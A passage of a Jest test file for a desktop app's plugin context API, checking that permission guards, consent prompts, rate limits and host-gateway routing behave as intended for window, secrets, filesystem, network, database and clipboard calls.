      expect(context.shortcuts.isAvailable("Ctrl+S")).toBe(true)
    })
  })

  describe("context menu api", () => {
    it("R11 context menu disabled predicate synchronously denies a cold source", async () => {
      const { bindPluginCallbacks } = await import("./invocation-identity")
      const { configurePersonalDispatchFence } = await import("@/lib/execution/personal-operation")
      const restore = configurePersonalDispatchFence(() => undefined)
      const disabled = jest.fn(() => false)
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const off = context.contextMenu.register({
        id: "r11",
        label: "R11",
        onClick: () => undefined,
        disabled,
      } as never)
      try {
        const { listContextMenuItemsForZone } = await import("@/lib/plugin/context-menu/registry")
        await Promise.resolve()
        const predicate = listContextMenuItemsForZone("canvas").find(
          (row) => row.id === `${plugin.manifest.id}:r11`
        )!.item.disabled
        if (typeof predicate !== "function")
          throw new Error("Missing registered disabled predicate")
        expect(
          bindPluginCallbacks(plugin.manifest.id, predicate, () => ({
            executionRunId: "r11-cold",
          }))({} as never)
        ).toBe(true)
        expect(disabled).not.toHaveBeenCalled()
      } finally {
        off()
        restore()
      }
    })
    it("answers a click with the registration of an id that stands, and with that one only", async () => {
      const context = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "cm-twice" } }),
        mockManager
      )
      const clicked: string[] = []
      const register = (label: string) =>
        context.contextMenu.register({
          id: "x",
          label,
          onClick: () => void clicked.push(label),
        } as never)
      const click = () => window.dispatchEvent(new CustomEvent("plugin-context-menu:cm-twice:x"))

      const endFirst = register("First")
      const endSecond = register("Second")
      const { getContextMenuItem } = await import("@/lib/plugin/context-menu/registry")
      await Promise.resolve()
      expect(getContextMenuItem("cm-twice:x")?.item.label).toBe("Second")
      click()
      endSecond()
      click()
      endFirst()
      click()
      expect(clicked).toEqual(["Second", "First"])
      expect(getContextMenuItem("cm-twice:x")).toBeUndefined()
    })
    it("should have register methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.contextMenu.register).toBe("function")
      expect(typeof context.contextMenu.registerMany).toBe("function")
    })
  })

  describe("window api", () => {
    beforeEach(() => {
      getPermissionGuard().grant("test-plugin", "extension:ui", { grantedBy: "user" })
    })

    it("should have create method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.window.create).toBe("function")
    })

    it("should have getter methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.window.getMain).toBe("function")
      expect(typeof context.window.getAll).toBe("function")
    })

    it("should have focus method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.window.focus).toBe("function")
    })

    it("should return main window", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      const mainWindow = context.window.getMain()
      expect(mainWindow.id).toBe("main")
      expect(mainWindow.title).toBe("Cognia")
    })

    it.each(["main", "child-window"])(
      "routes window controls through the plugin bridge for %s",
      async (windowId) => {
        const plugin = createMockPlugin()
        const context = createPluginContext(plugin, mockManager)
        const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
        const envelope = (data: unknown) => ({
          success: true,
          data,
          requestId: "req-test",
          runtimeVersion: "2.0.0",
          compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
        })
        mockInvoke.mockResolvedValueOnce(envelope(windowId))
        const win =
          windowId === "main"
            ? context.window.getMain()
            : await context.window.create({ title: "Child", url: "/plugin-window" })
        // Main is already available and does not issue a create request.
        mockInvoke.mockReset().mockResolvedValue(envelope(null))

        await win.minimize()
        await win.maximize()
        await win.unmaximize()
        await win.setAlwaysOnTop(true)
        await win.setAlwaysOnTop(false)

        const operations = [
          ["minimize", { windowId }],
          ["maximize", { windowId }],
          ["unmaximize", { windowId }],
          ["setAlwaysOnTop", { windowId, flag: true }],
          ["setAlwaysOnTop", { windowId, flag: false }],
        ]
        expect(mockInvoke).toHaveBeenCalledTimes(operations.length)
        operations.forEach(([op, payload], index) => {
          expect(mockInvoke).toHaveBeenNthCalledWith(
            index + 1,
            "plugin_api_invoke",
            expect.objectContaining({
              request: expect.objectContaining({
                pluginId: plugin.manifest.id,
                api: `window:${op}`,
                payload,
              }),
            })
          )
        })
      }
    )

    it("getSize queries the real host window instead of returning a placeholder", async () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValueOnce({
        success: true,
        data: { width: 1280, height: 720 },
        requestId: "req-test",
        runtimeVersion: "2.0.0",
        compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
      })

      const size = await context.window.getMain().getSize()

      expect(size).toEqual({ width: 1280, height: 720 })
      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            api: "window:getSize",
            payload: { windowId: "main" },
          }),
        })
      )
    })
  })

  describe("secrets api", () => {
    it("should have store and get methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.secrets.store).toBe("function")
      expect(typeof context.secrets.get).toBe("function")
    })

    it("should have delete and has methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.secrets.delete).toBe("function")
      expect(typeof context.secrets.has).toBe("function")
    })

    const okEnvelope = (data: unknown) => ({
      success: true,
      data,
      requestId: "req-test",
      runtimeVersion: "2.0.0",
      compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
    })

    it("store() sends the secrets:set wire op so the host gateway accepts it", async () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      // secrets-api checks isTauri at call time; flip to the desktop gateway
      // path only for the call so context creation doesn't consume the mock.
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValue(okEnvelope(null))

      await context.secrets.store("api-key", "secret-value")

      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            api: "secrets:set",
            payload: { key: "api-key", value: "secret-value" },
          }),
        })
      )
    })

    it("has() reads via secrets:get and returns true/false on presence", async () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>

      mockInvoke.mockResolvedValueOnce(okEnvelope("present"))
      expect(await context.secrets.has("known")).toBe(true)

      mockInvoke.mockResolvedValueOnce(okEnvelope(null))
      expect(await context.secrets.has("missing")).toBe(false)

      expect(mockInvoke).toHaveBeenLastCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({ api: "secrets:get", payload: { key: "missing" } }),
        })
      )
    })
  })

  describe("native ctx permission boundary", () => {
    const okEnvelope = (data: unknown) => ({
      success: true,
      data,
      requestId: "req-test",
      runtimeVersion: "2.0.0",
      compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
    })

    it("fs read fails closed when the plugin never declared filesystem:read", () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", []) // declares nothing
      const context = createPluginContext(createMockPlugin(), mockManager)

      // filesystem:read is silent-tier → the guard rejects synchronously.
      expect(() => context.fs.readText("notes.txt")).toThrow(PermissionError)
    })

    it("B05: a manifest optional grant unlocks the full context's filesystem API", async () => {
      const win = window as unknown as Record<string, unknown>
      win.__TAURI_INTERNALS__ = {}
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", [])
      revokePluginPermissions("test-plugin")
      clearPermissionRequests()
      const context = createFullPluginContext(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            permissions: [],
            optionalPermissions: ["filesystem:read"],
          },
        }),
        mockManager
      )
      expect(context.permissions.hasPermission("filesystem:read")).toBe(false)
      expect(() => context.fs.readText("notes.txt")).toThrow(/permission|filesystem:read/i)
      const unsubscribe = subscribePermissionRequests((state) => {
        if (state.current) resolvePluginPermission(state.current.id, true)
      })
      try {
        await expect(context.permissions.requestPermission("filesystem:read")).resolves.toBe(true)
        mockIsTauri.mockReturnValue(true)
        ;(invoke as jest.Mock).mockResolvedValueOnce(okEnvelope("contents"))
        await expect(context.fs.readText("notes.txt")).resolves.toBe("contents")
      } finally {
        delete win.__TAURI_INTERNALS__
        unsubscribe()
        clearPermissionRequests()
      }
    })

    it("network egress is denied when the plugin never declared network:fetch", () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", [])
      const context = createPluginContext(createMockPlugin(), mockManager)

      // Undeclared → no confirm-tier row → the guard's synchronous fast-path
      // gate rejects the call before it can reach the network.
      expect(() => context.network.get("https://api.example.com/data")).toThrow(PermissionError)
    })

    describe("ctx.endpoints", () => {
      type Endpoints = ReturnType<typeof createPluginContext>["endpoints"]
      const kinds: Array<
        [string, PluginPermission, string, (endpoints: Endpoints) => Promise<unknown>]
      > = [
        ["run", "endpoint:program", "endpoint:run", (e) => e.run("one", ["list"])],
        ["fetch", "endpoint:http", "endpoint:fetch", (e) => e.fetch("one", "/v1/models")],
        ["callTool", "endpoint:mcp", "endpoint:authorizeTool", (e) => e.callTool("one", "t", {})],
      ]
      const every = kinds.map(([, permission]) => permission)

      const endpointsWith = (permissions: PluginPermission[]) => {
        resetPermissionGuard()
        getPermissionGuard().registerPlugin("test-plugin", permissions)
        mockIsTauri.mockReturnValue(true)
        // The Host refuses each call, so that none goes on to a real service.
        ;(invoke as jest.Mock).mockReset().mockRejectedValue(new Error("refused by the Host"))
        return createPluginContext(createMockPlugin(), mockManager).endpoints
      }
      afterEach(() => {
        ;(invoke as jest.Mock).mockReset().mockResolvedValue(null)
      })

      it.each(kinds)(
        "%s needs %s, and no other endpoint permission will do",
        (_m, own, _a, ask) => {
          for (const held of [[], every.filter((permission) => permission !== own)]) {
            const endpoints = endpointsWith(held)
            expect(() => ask(endpoints)).toThrow(
              expect.objectContaining({ name: "PermissionError", permission: own })
            )
            expect(invoke).not.toHaveBeenCalled()
          }
        }
      )

      it.each(kinds)(
        "%s reaches the Host with %s alone, without a prompt",
        async (_m, own, api, ask) => {
          await expect(ask(endpointsWith([own]))).rejects.toThrow("refused by the Host")
          expect((invoke as jest.Mock).mock.calls).toEqual([
            ["plugin_api_invoke", { request: expect.objectContaining({ api }) }],
          ])
        }
      )
    })

    it("db query fails closed without the database:read grant", () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", [])
      const context = createPluginContext(createMockPlugin(), mockManager)

      // database:read is silent-tier → the guard rejects synchronously.
      expect(() => context.db.query("SELECT 1")).toThrow(PermissionError)
    })

    it("db query reaches the gateway with the database:read grant", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["database:read"])
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValueOnce(okEnvelope([{ n: 1 }]))
      const context = createPluginContext(createMockPlugin(), mockManager)

      const rows = await context.db.query("SELECT 1 AS n")

      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({ api: "db:query" }),
        })
      )
      expect(rows).toEqual([{ n: 1 }])
    })

    describe("ctx.db", () => {
      /** Answers by api and records what crossed the wire, as JSON carries it. */
      const databaseHost = (answers: Record<string, unknown> = {}) => {
        resetPermissionGuard()
        getPermissionGuard().registerPlugin("test-plugin", ["database:read", "database:write"])
        mockIsTauri.mockReturnValue(true)
        const calls: { api: string; payload: Record<string, unknown> }[] = []
        ;(invoke as jest.Mock).mockReset().mockImplementation(async (_command, { request }) => {
          calls.push(JSON.parse(JSON.stringify({ api: request.api, payload: request.payload })))
          return okEnvelope(answers[request.api] ?? null)
        })
        const { db } = createPluginContext(createMockPlugin(), mockManager)
        return { db, calls }
      }
      afterEach(() => {
        jest.useRealTimers()
        mockRateLimitCheck.mockReset()
        ;(invoke as jest.Mock).mockReset()
      })

      it("sends bytes as a blob and returns them as Uint8Array, in and out of a transaction", async () => {
        const rows = () => [{ id: 1, body: { $blob: "AAH/" }, note: null }]
        const { db, calls } = databaseHost({ "db:query": rows(), "db:txQuery": rows() })
        const bytes = Uint8Array.from([0, 1, 255])
        // Views with an offset must not send the rest of their buffer.
        const inside = Uint8Array.from([9, 0, 1, 255, 9]).subarray(1, 4)
        const params = [bytes, bytes.buffer, inside, "text", 2, null, { a: 1 }]

        await db.execute("INSERT", params)
        const read = [await db.query("SELECT", params)]
        await db.transaction(async (tx) => {
          await tx.execute("INSERT", params)
          read.push(await tx.query("SELECT", params))
        })

        const blob = { $blob: "AAH/" }
        const statements = calls.filter(({ payload }) => payload.sql)
        expect(statements.map(({ api }) => api)).toEqual([
          "db:execute",
          "db:query",
          "db:txExecute",
          "db:txQuery",
        ])
        for (const { payload } of statements) {
          expect(payload.params).toEqual([blob, blob, blob, "text", 2, null, { a: 1 }])
        }
        for (const result of read) expect(result).toEqual([{ id: 1, body: bytes, note: null }])
      })

      it("stores an object that looks like a blob as the JSON it is", async () => {
        const { db, calls } = databaseHost()
        await db.execute("INSERT", [{ $blob: "AAH/" }, { $blob: "AAH/", more: 1 }])
        expect(calls[0].payload.params).toEqual(['{"$blob":"AAH/"}', { $blob: "AAH/", more: 1 }])
      })

      it("converts column defaults like parameters", async () => {
        const { db, calls } = databaseHost()
        await db.createTable("files", {
          columns: [
            { name: "id", type: "integer" },
            { name: "body", type: "blob", default: Uint8Array.from([0, 1, 255]) },
            { name: "size", type: "integer", default: 0 },
          ],
          indexes: [{ name: "files_size", columns: ["size"] }],
        })
        expect(calls[0].payload).toEqual({
          name: "files",
          schema: {
            columns: [
              { name: "id", type: "integer" },
              { name: "body", type: "blob", default: { $blob: "AAH/" } },
              { name: "size", type: "integer", default: 0 },
            ],
            indexes: [{ name: "files_size", columns: ["size"] }],
          },
        })
      })

      it("commits a transaction whose statements used the last of the rate limit", async () => {
        const { PluginRateLimiter, DEFAULT_RATE_LIMITS } = jest.requireActual<
          typeof import("@/lib/plugin/security/rate-limiter")
        >("@/lib/plugin/security/rate-limiter")
        const limiter = new PluginRateLimiter()
        mockRateLimitCheck.mockImplementation((id, operation) => limiter.check(id, operation))
        // No token comes back while the clock stands still.
        jest.useFakeTimers()
        const { db, calls } = databaseHost()
        const capacity = DEFAULT_RATE_LIMITS["db:execute"].capacity
        await db.transaction(async (tx) => {
          // Opening the transaction took the first token.
          for (let index = 1; index < capacity; index += 1) await tx.execute("INSERT")
        })
        expect(calls.at(-1)?.api).toBe("db:commit")
        expect(calls.some(({ api }) => api === "db:rollback")).toBe(false)

        // Statements stay limited, and a refused one still rolls back.
        limiter.reset()
        await expect(
          db.transaction(async (tx) => {
            for (let index = 0; index < capacity; index += 1) await tx.execute("INSERT")
          })
        ).rejects.toThrow("Rate limit exceeded for db:execute")
        expect(calls.at(-1)?.api).toBe("db:rollback")
      })

      it("asks for the permissions the contract catalog declares", () => {
        const { db } = databaseHost()
        const needed = Object.keys(db).map((method) => {
          const contract = getPluginApiMethodContract(`db.${method}`)
          return [method, contract?.requiredPermissions] as const
        })
        expect(needed).toHaveLength(6)
        for (const [method, permissions] of needed) {
          expect(permissions).toHaveLength(1)
          const other = permissions![0] === "database:read" ? "database:write" : "database:read"
          resetPermissionGuard()
          getPermissionGuard().registerPlugin("test-plugin", [other])
          const refused = createPluginContext(createMockPlugin(), mockManager).db
          expect(() => (refused[method as "query"] as (sql: string) => unknown)("x")).toThrow(
            PermissionError
          )
        }
      })
    })

    it("network egress persists a host ledger grant after consent on desktop", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["network:fetch"])
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValue(okEnvelope({ ok: true, status: 200, data: {} }))
      // Declare an allowlist covering the target host — undeclared egress is
      // now denied fail-closed before the consent path could even fire.
      const context = createPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, networkAccess: { allowedDomains: ["example.com"] } },
        }),
        mockManager
      )

      await context.network.get("https://api.example.com/data")

      // network:fetch is now confirm-tier → the consent path fires the
      // onConsentGranted hook, which mirrors the grant to the Rust ledger so the
      // gateway call that follows isn't denied by the independent host gate.
      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_permission_grant",
        expect.objectContaining({ pluginId: "test-plugin", permission: "network:fetch" })
      )
    })

    it("reaches a port of the plugin's own process, and no other loopback address", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["network:fetch"])
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValue(okEnvelope({ ok: true, status: 200, data: {} }))
      const { noteProcessRecord, clearPersistentProcesses } = jest.requireActual<
        typeof import("@/lib/plugin/persistent-processes/store")
      >("@/lib/plugin/persistent-processes/store")
      const { processRecord } = jest.requireActual<
        typeof import("@/lib/plugin/persistent-processes/test-record")
      >("@/lib/plugin/persistent-processes/test-record")
      const context = createPluginContext(
        createMockPlugin({
          manifest: {
            ...mockManifest,
            networkAccess: {
              processes: [{ process: "api", port: "http", methods: ["GET"], paths: ["/status"] }],
            },
          },
        }),
        mockManager
      )
      const ask = () => context.network.get("http://127.0.0.1:41001/status")
      try {
        await expect(ask()).rejects.toThrow()
        noteProcessRecord(processRecord({ ownerId: "other-plugin", instanceId: "theirs" }))
        await expect(ask()).rejects.toThrow()
        noteProcessRecord(processRecord({ ownerId: "test-plugin" }))
        await expect(ask()).resolves.toMatchObject({ status: 200 })
        await expect(context.network.get("http://127.0.0.1:41001/admin")).rejects.toThrow()
        await expect(context.network.get("http://127.0.0.1:41002/status")).rejects.toThrow()
      } finally {
        clearPersistentProcesses()
      }
    })

    it("guards every method of persistentProcesses with its permission", () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["process:spawn"])
      const { persistentProcesses } = createPluginContext(createMockPlugin(), mockManager)
      // Its own keys, so that a method that is added cannot be left out here.
      const methods = Object.keys(persistentProcesses) as Array<keyof typeof persistentProcesses>
      expect(methods).toEqual(expect.arrayContaining(["start", "waitUntilReady", "write"]))
      for (const method of methods) {
        expect(() => (persistentProcesses[method] as (id: string) => unknown)("x")).toThrow(
          PermissionError
        )
      }
    })

    it("passes an explicit upload file-content policy to the native gateway", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["network:upload"])
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockResolvedValue(okEnvelope({ ok: true, status: 200, data: {} }))
      const context = createPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, networkAccess: { allowedDomains: ["example.com"] } },
        }),
        mockManager
      )

      await context.network.upload("https://files.example.com/upload", "report.txt", {
        fileContentPolicy: "allow",
        dataClassification: "internal",
      })

      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            api: "network:upload",
            payload: expect.objectContaining({
              fileContentPolicy: "allow",
              dataClassification: "internal",
            }),
          }),
        })
      )
    })

    it("rejects an allowed upload without an explicit data classification", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["network:upload"])
      mockIsTauri.mockReturnValue(true)
      const context = createPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, networkAccess: { allowedDomains: ["example.com"] } },
        }),
        mockManager
      )

      await expect(
        context.network.upload("https://files.example.com/upload", "report.txt", {
          fileContentPolicy: "allow",
        })
      ).rejects.toThrow(/requires dataClassification/)
    })

    it("blocks upload file content by default before invoking the native gateway", async () => {
      resetPermissionGuard()
      getPermissionGuard().registerPlugin("test-plugin", ["network:upload"])
      mockIsTauri.mockReturnValue(true)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      const context = createPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, networkAccess: { allowedDomains: ["example.com"] } },
        }),
        mockManager
      )

      await expect(
        context.network.upload("https://files.example.com/upload", "report.txt")
      ).rejects.toThrow(/file content is blocked/)
      expect(mockInvoke).not.toHaveBeenCalledWith("plugin_api_invoke", expect.anything())
    })
  })

  describe("browser runtime adapters", () => {
    it.each([false, true])(
      "cancels clipboard operations while consent is pending (gateway=%s)",
      async (gateway) => {
        mockIsTauri.mockReturnValue(gateway)
        const guard = getPermissionGuard()
        guard.setTier("test-plugin", "clipboard:write", "confirm")
        const { clipboard } = createPluginContext(createMockPlugin(), mockManager)
        const controller = new AbortController()
        const options = { signal: controller.signal }
        const approval = Promise.withResolvers<boolean>()
        const consent = jest
          .spyOn(getPluginConsentBroker(), "request")
          .mockReturnValue(approval.promise)
        const write = jest.fn()
        const writeText = jest.fn()
        Object.defineProperty(navigator, "clipboard", {
          configurable: true,
          value: { write, writeText },
        })
        const previous = globalThis.ClipboardItem
        globalThis.ClipboardItem = Object.assign(jest.fn(), { supports: () => true })
        try {
          const operations = [
            clipboard.writeImage(Uint8Array.of(1), "png", options),
            clipboard.writeText("pending", options),
            clipboard.clear(options),
          ]
          expect(consent).toHaveBeenCalledTimes(3)
          controller.abort()
          approval.resolve(true)
          const results = await Promise.allSettled(operations)
          expect(write).not.toHaveBeenCalled()
          expect(writeText).not.toHaveBeenCalled()
          expect(invoke).not.toHaveBeenCalledWith("plugin_api_invoke", expect.anything())
          for (const result of results)
            expect(result).toMatchObject({ status: "rejected", reason: { name: "AbortError" } })
          for (const [, delivery] of consent.mock.calls)
            expect(delivery?.signal).toBe(options.signal)
        } finally {
          consent.mockRestore()
          globalThis.ClipboardItem = previous
        }
      }
    )

    it("distinguishes an empty browser clipboard from missing APIs and denied reads", async () => {
      const { clipboard } = createPluginContext(createMockPlugin(), mockManager)
      const readText = jest.fn().mockResolvedValue("")
      const read = jest.fn().mockResolvedValue([])
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: { readText, read },
      })
      await expect(clipboard.hasText()).resolves.toBe(false)
      await expect(clipboard.hasImage()).resolves.toBe(false)
      const denied = new DOMException("Permission denied", "NotAllowedError")
      readText.mockRejectedValueOnce(denied)
      read.mockRejectedValueOnce(denied)
      await expect(clipboard.hasText()).rejects.toBe(denied)
      await expect(clipboard.hasImage()).rejects.toBe(denied)
      Object.defineProperty(navigator, "clipboard", { configurable: true, value: {} })
      await expect(clipboard.hasText()).rejects.toMatchObject({ code: "NOT_SUPPORTED" })
      await expect(clipboard.hasImage()).rejects.toMatchObject({ code: "NOT_SUPPORTED" })
    })

    it("uses browser clipboard APIs when tauri is unavailable", async () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const invokeMock = invoke as jest.Mock

      await expect(context.clipboard.readText()).resolves.toBe("browser clipboard")

      expect(navigator.clipboard.readText).toHaveBeenCalled()
      expect(invokeMock).not.toHaveBeenCalledWith("plugin_api_invoke", expect.anything())
    })

    it("rejects filesystem reads with NOT_SUPPORTED in browser runtime", async () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      await expect(context.fs.readText("/workspace/file.txt")).rejects.toThrow(
        /requires the Cognia desktop app/i
      )
    })
  })
})

describe("createFullPluginContext", () => {
  it("uses the Host plugin invocation for memory reads instead of caller option fields", async () => {
    const plugin = createMockPlugin({
      manifest: { ...mockManifest, permissions: ["agent:shared-memory:read", "twin:read"] },
    })
    getPermissionGuard().grant(plugin.manifest.id, "agent:shared-memory:read")
    getPermissionGuard().grant(plugin.manifest.id, "twin:read")
    initializePluginPermissions(plugin.manifest.id, ["agent:shared-memory:read", "twin:read"])
    const context = createFullPluginContext(plugin, mockManager)
    const host = { sessionId: "host-session", executionRunId: "host-run" }
    await withPluginExecutionContext(plugin.manifest.id, host, async () => {
      await context.agent.context.readSharedMemory("team", { tags: ["tag"] })
      await context.agent.context.queryTwinMemory("character", "query", { topK: 2 })
    })
    expect(readSharedMemory).toHaveBeenLastCalledWith("team", { tags: ["tag"] }, host)
    expect(queryTwinMemory).toHaveBeenLastCalledWith("character", "query", { topK: 2 }, host)
  })
  it("binds library imports to the consumer and its final guarded context", async () => {
    const plugin = createMockPlugin()
    plugin.manifest.permissions = [...(plugin.manifest.permissions ?? []), "ipc:call"]
    getPermissionGuard().grant(plugin.manifest.id, "ipc:call")
    const context = createFullPluginContext(plugin, mockManager)
    jest.mocked(mockManager.importLibraryModule).mockResolvedValue({ answer: 42 })
    await expect(context.libraries.importModule("library", "utils")).resolves.toEqual({
      answer: 42,
    })
    expect(mockManager.importLibraryModule).toHaveBeenCalledWith(
      plugin.manifest.id,
      "library",
      "utils",
      context
    )
  })
  it("rejects retained library imports after the consumer context is disposed", async () => {
    const plugin = createMockPlugin()
    plugin.manifest.permissions = [...(plugin.manifest.permissions ?? []), "ipc:call"]
    getPermissionGuard().grant(plugin.manifest.id, "ipc:call")
    const scope = new PluginDisposableScope(plugin.manifest.id, 1)
    const manager = {
      ...mockManager,
      getPluginDisposableScope: () => scope,
    } as unknown as PluginManager
    const context = createFullPluginContext(plugin, manager)
    await scope.dispose()
    jest.mocked(mockManager.importLibraryModule).mockClear()
    await expect(context.libraries.importModule("library", "utils")).rejects.toThrow(
      "activation has ended"
    )
    expect(mockManager.importLibraryModule).not.toHaveBeenCalled()
  })

  it("passes the installed clone host declaration to the workspace consent gate", async () => {
    const plugin = createMockPlugin()
    plugin.manifest = {
      ...plugin.manifest,
      permissions: ["git:write"],
      workspaceCloneHosts: ["git.example.com"],
    }
    getPermissionGuard().grant(plugin.manifest.id, "git:write")
    const consent = jest.spyOn(getPluginConsentBroker(), "request").mockResolvedValue(false)
    try {
      const context = createFullPluginContext(plugin, mockManager)
      await expect(
        context.workspace.acquire({ kind: "auto", input: "git.example.com/o/r" })
      ).rejects.toThrow("consent denied")
      expect(consent).toHaveBeenCalledWith(
        expect.objectContaining({
          pluginId: plugin.manifest.id,
          scope: "workspace-clone:git.example.com",
        })
      )
    } finally {
      consent.mockRestore()
    }
  })

  it("wires link registration to live permission grants and its lifecycle scope", async () => {
    clearAllLinkMatchers()
    const scope = new PluginDisposableScope("test-plugin")
    const manager = {
      ...mockManager,
      getPluginDisposableScope: () => scope,
    } as unknown as PluginManager
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, manager)
    const definition = { id: "links", patterns: ["github.com/**"], component: () => null }
    expect(() => context.chat.registerLinkMatcher(definition)).toThrow(/extension:ui/)
    initializePluginPermissions(plugin.manifest.id, ["extension:ui"])
    context.chat.registerLinkMatcher(definition)
    expect(getLinkMatcher("https://github.com/foo")?.pluginId).toBe(plugin.manifest.id)
    revokePluginPermissions(plugin.manifest.id)
    expect(() => context.chat.registerLinkMatcher({ ...definition, id: "new" })).toThrow(
      /extension:ui/
    )
    await scope.dispose()
    expect(getLinkMatcher("https://github.com/foo")).toBeUndefined()
    clearAllLinkMatchers()
  })

  it("should create context with base APIs", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(context.pluginId).toBe("test-plugin")
    expect(context.logger).toBeDefined()
    expect(context.storage).toBeDefined()
  })

  it("should create context with feature APIs", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)

    expect(context.session).toBeDefined()
    expect(context.project).toBeDefined()
    expect(context.vector).toBeDefined()
    expect(context.theme).toBeDefined()
    expect(context.export).toBeDefined()
    expect(context.i18n).toBeDefined()
    expect(context.canvas).toBeDefined()
    expect(context.artifact).toBeDefined()
    expect(context.media).toBeDefined()
    expect(context.notifications).toBeDefined()
    expect(context.ai).toBeDefined()
    expect(context.extensions).toBeDefined()
    expect(context.permissions).toBeDefined()
    expect(context.contextPanels).toBeDefined()
    expect(context.memory).toBeDefined()
    expect(context.pet).toBeDefined()
    expect(context.webview).toBeDefined()
    expect(context.auth).toBeDefined()
    expect(context.uri).toBeDefined()
    expect(context.lifecycle.signal).toBeInstanceOf(AbortSignal)
  })

  it("aborts the generation before running ctx.lifecycle cleanup", async () => {
    const scope = new PluginDisposableScope("test-plugin", 9)
    const observations: boolean[] = []
    const manager = {
      getPluginPointGovernanceMode: jest.fn(() => "warn"),
      getPluginDisposableScope: jest.fn(() => scope),
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
    } as unknown as PluginManager
    const context = createFullPluginContext(createMockPlugin(), manager)
    context.lifecycle.onDispose(() => {
      observations.push(context.lifecycle.signal.aborted)
    })

    await scope.dispose()

    expect(context.lifecycle.signal.aborted).toBe(true)
    expect(observations).toEqual([true])
  })

  it("enrolls registration disposers in the manager lifecycle scope", async () => {
    const scope = new PluginDisposableScope("test-plugin")
    const audit = jest.fn()
    const unsubscribeAudit = subscribePluginApiAudit(audit)
    const manager = {
      getPluginPointGovernanceMode: jest.fn(() => "warn"),
      getPluginDisposableScope: jest.fn(() => scope),
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
    } as unknown as PluginManager
    const context = createFullPluginContext(createMockPlugin(), manager)

    context.events.on("test-event", () => undefined)

    await expect(scope.dispose()).resolves.toEqual({ disposed: 2, failures: [] })
    expect(audit).toHaveBeenCalledTimes(1)
    expect(audit).toHaveBeenCalledWith(
      expect.objectContaining({ methodId: "events.on", outcome: "allowed" })
    )
    unsubscribeAudit()
  })

  it("keeps the legacy cleanup path available when ledger v2 is explicitly disabled", async () => {
    const scope = new PluginDisposableScope("test-plugin")
    const manager = {
      getPluginPointGovernanceMode: jest.fn(() => "warn"),
      getPluginDisposableScope: jest.fn(() => scope),
      createPluginServicesAPI: mockManager.createPluginServicesAPI,
      isPluginLedgerV2Enabled: jest.fn(() => false),
